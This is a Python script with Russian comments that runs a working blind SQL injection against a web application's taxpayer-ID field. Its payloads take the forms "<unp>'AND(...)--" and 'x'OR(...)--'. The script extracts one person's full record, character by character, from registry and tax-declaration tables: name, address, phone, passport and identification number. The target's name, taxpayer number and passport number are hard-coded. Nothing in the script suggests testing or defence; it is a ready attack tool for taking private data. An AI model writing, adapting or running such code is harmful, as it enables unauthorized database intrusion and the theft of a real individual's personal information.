"""Все данные на субъекта: полная карточка из внешнего реестра и декларация.

Канал — тот же слепой оракул (1 бит на ответ), инъекция идёт в слот УНП:
приложение строит `WHERE UNP='<unp>'`, значение вставляется без экранирования.
Форма `<unp>'AND(<условие>)--` сохраняет индексный доступ приложения.

Читается всё, что лежит на субъекта:
  * REESTRFL_REM — внешний реестр: ФИО, адрес (город/улица/дом/квартира),
    телефон, паспорт, ИНП;
  * REESTRFL_RN — реестр приложения: паспорт, идентификационный номер, ИМНС;
  * TNS04001/TNS04004 — декларация: адрес, контакты, паспорт.

Форма выражения выбирается по лимиту поля (100 B):
  якорная форма (16 B) + диапазонный поиск — если выражение ≤ 51 симв.;
  форма OR (9 B) + диапазонный поиск — если выражение ≤ 58 симв.;
  иначе — равенство с кодом байта (одна проверка на код).

    python3 person_all.py --budget 600 [--table REESTRFL_REM]
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_row  # noqa: E402
from rpc import build_frame  # noqa: E402
import rows  # noqa: E402

UNP = '100682474'
FIO = 'Лесковская Тамара Афанасьевна'
CLN = '4270138B022PB8'
MAX_PAYLOAD = 100
ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                    '..', '..'))
LOGPATH = os.path.join(ROOT, 'data', 'grp', 'person_all.log')
OUTPATH = os.path.join(ROOT, 'data', 'grp', 'person_all.json')
SCHEMA = os.path.join(ROOT, 'data', 'grp', 'schema_columns.json')

FREQ = person_row.FREQ
STATS = {'requests': 0, 'seconds': 0.0}
DEADLINE = [None]


def log(msg):
    with open(LOGPATH, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
        fh.flush()
    print(msg, flush=True)


def _post(fio, unp):
    frame = build_frame(fio, unp)
    st, data, elapsed = rows.post(frame, timeout=30)
    text = data.decode('utf8', 'replace')
    if st != 200:
        raise rows.Rejected('HTTP %d' % st)
    if '//OK[' in text:
        return True, elapsed
    if 'ActionException' in text:
        return False, elapsed
    raise rows.Rejected('неожиданный ответ: %s' % text[:140])


def oracle(cond, mode='anchor', retries=2):
    """Истина/ложь по условию. mode: anchor — фильтр приложения сохранён."""
    if mode == 'anchor':
        payload = "%s'AND(%s)--" % (UNP, cond)
    else:
        payload = "x'OR(%s)--" % cond
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        raise ValueError('полезная нагрузка %d B — лимит %d B' % (size, MAX_PAYLOAD))
    for attempt in range(retries + 1):
        try:
            ok, elapsed = _post(FIO, payload)
            STATS['requests'] += 1
            STATS['seconds'] += elapsed
            return ok
        except rows.Rejected:
            raise
        except Exception:
            if attempt == retries:
                raise
            time.sleep(0.5)
    return False


def fits(cond, mode):
    overhead = 16 if mode == 'anchor' else 9
    return len((("x" * overhead + cond).encode('utf-8'))) <= MAX_PAYLOAD


def out_of_time():
    return DEADLINE[0] is not None and time.time() > DEADLINE[0]


# --- чтение значения выражения --------------------------------------------

def read_byte(expr, pos, mode):
    """Байт в позиции: диапазонный поиск (≈8 проб) либо равенство с кодом."""
    def rng(a, b):
        return oracle('ASCII(SUBSTR(%s,%d))BETWEEN %d AND %d' % (expr, pos, a, b), mode)

    def eq(code):
        return oracle('ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, code), mode)

    cond = 'ASCII(SUBSTR(%s,%d))BETWEEN 1 AND 255' % (expr, pos)
    if fits(cond, mode):
        if not rng(1, 255):
            return None
        lo, hi = 1, 255
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if rng(mid, 255):
                lo = mid
            else:
                hi = mid - 1
        return lo
    cond = 'ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, 32)
    if not fits(cond, mode):
        return None
    for code in FREQ:
        if eq(code):
            return code
    return None


def read_length(expr, mode):
    def at_least(v):
        cond = 'LENGTH(%s)BETWEEN %d AND 999' % (expr, v)
        if not fits(cond, mode):
            raise ValueError('длина не помещается')
        return oracle(cond, mode)
    try:
        if not at_least(1):
            return 0
        lo, hi = 1, 120
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if at_least(mid):
                lo = mid
            else:
                hi = mid - 1
        return lo
    except ValueError:
        return 0


def read_value(expr, pool, mode, maxlen=120):
    length = read_length(expr, mode)
    if not length:
        return ''
    raw = list(pool.map(lambda p: read_byte(expr, p, mode), range(1, length + 1)))
    out = bytearray()
    for value in raw:
        if value is None:
            break
        out.append(value)
    blob = bytes(out)
    try:
        return blob.decode('utf-8')
    except UnicodeDecodeError:
        return blob.decode('cp1251', 'replace')


def pick_mode(expr):
    """Форма, при которой условие влезает в поле; вернуть (режим, форма_проб)."""
    rng = 'ASCII(SUBSTR(%s,1))BETWEEN 1 AND 255' % expr
    eq = 'ASCII(SUBSTR(%s,1))=32' % expr
    if fits(rng, 'anchor'):
        return 'anchor', 'range'
    if fits(rng, 'or'):
        return 'or', 'range'
    if fits(eq, 'anchor'):
        return 'anchor', 'eq'
    if fits(eq, 'or'):
        return 'or', 'eq'
    return None, None


def probe_once(cond, mode):
    t0 = time.time()
    try:
        value = oracle(cond, mode)
        return value, time.time() - t0
    except Exception as exc:
        return None, time.time() - t0, str(exc)[:60]


def main():
    global UNP, FIO, OUTPATH, LOGPATH
    budget = 600.0
    only_table = None
    for i, arg in enumerate(sys.argv):
        if arg == '--budget' and i + 1 < len(sys.argv):
            budget = float(sys.argv[i + 1])
        if arg == '--table' and i + 1 < len(sys.argv):
            only_table = sys.argv[i + 1]
        if arg == '--unp' and i + 1 < len(sys.argv):
            UNP = sys.argv[i + 1]
        if arg == '--fio' and i + 1 < len(sys.argv):
            FIO = sys.argv[i + 1]
        if arg == '--out' and i + 1 < len(sys.argv):
            OUTPATH = sys.argv[i + 1]
            LOGPATH = os.path.splitext(OUTPATH)[0] + '.log'
    started = time.time()
    DEADLINE[0] = started + budget
    open(LOGPATH, 'w').close()

    schema = json.load(open(SCHEMA, encoding='utf-8'))
    pool = ThreadPoolExecutor(max_workers=16)

    # --- фаза 1: где лежат строки субъекта ---------------------------------
    candidates = [
        ('REESTRFL_REM', 'UNN=100682474'),
        ('REESTRFL_REM', "UNN='100682474'"),
        ('REESTRFL_RN', 'UNP=100682474'),
        ('TNS04001', "CLN='%s'" % CLN),
        ('TNS04004', "VPASP='MC0902552'"),
        ('TNS04004', "CLN='%s'" % CLN),
        ('NRZ04004', "VPASP='MC0902552'"),
        ('MNS04001', "CLN='%s'" % CLN),
        ('WNS04001', "CLN='%s'" % CLN),
    ]
    if only_table:
        candidates = [c for c in candidates if c[0] == only_table]

    log('фаза 1: поиск строк субъекта…')
    found = []
    for table, key in candidates:
        if out_of_time():
            break
        cond = 'EXISTS(SELECT 1 FROM %s WHERE %s)' % (table, key)
        ok, sec = probe_once(cond, 'anchor')
        log('  %-14s %-24s %s (%.1f s)' % (table, key,
                                           'ЕСТЬ' if ok else 'нет', sec))
        if not ok:
            continue
        count_cond = '(SELECT COUNT(*) FROM %s WHERE %s)BETWEEN 1 AND 9' % (table, key)
        many, sec = probe_once(count_cond, 'anchor')
        one = None
        if many:
            one_cond = '(SELECT COUNT(*) FROM %s WHERE %s)=1' % (table, key)
            one, sec2 = probe_once(one_cond, 'anchor')
        log('    строк: %s' % ('1' if one else ('несколько' if many else '?')))
        found.append({'table': table, 'key': key, 'single': bool(one)})

    # --- фаза 2: чтение полей --------------------------------------------
    result = {'unp': UNP, 'fio': FIO, 'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
              'sources': []}
    for source in found:
        table, key = source['table'], source['key']
        cols = schema.get(table, {}).get('identifiers', [])
        # только те колонки, что помещаются в выражение
        usable = []
        for col in cols:
            expr = "(SELECT %s FROM %s WHERE %s)" % (col, table, key)
            if not source['single']:
                expr = "(SELECT MIN(%s) FROM %s WHERE %s)" % (col, table, key)
            mode, form = pick_mode(expr)
            if mode:
                usable.append((col, expr, mode, form))
        log('фаза 2: %s — читаем %d из %d колонок' % (table, len(usable), len(cols)))
        entry = {'table': table, 'key': key, 'fields': {}}
        for col, expr, mode, form in usable:
            if out_of_time():
                entry['fields'][col] = '<время вышло>'
                continue
            value = read_value(expr, pool, mode)
            entry['fields'][col] = value
            log('  %-16s %r' % (col, value))
        result['sources'].append(entry)

    result['requests'] = STATS['requests']
    result['seconds'] = round(time.time() - started, 1)
    with open(OUTPATH, 'w', encoding='utf-8') as fh:
        json.dump(result, fh, ensure_ascii=False, indent=1)
    log('запросов: %d  время: %.1f s  записано: %s'
        % (STATS['requests'], result['seconds'], OUTPATH))
    pool.shutdown(wait=False, cancel_futures=True)


if __name__ == '__main__':
    main()
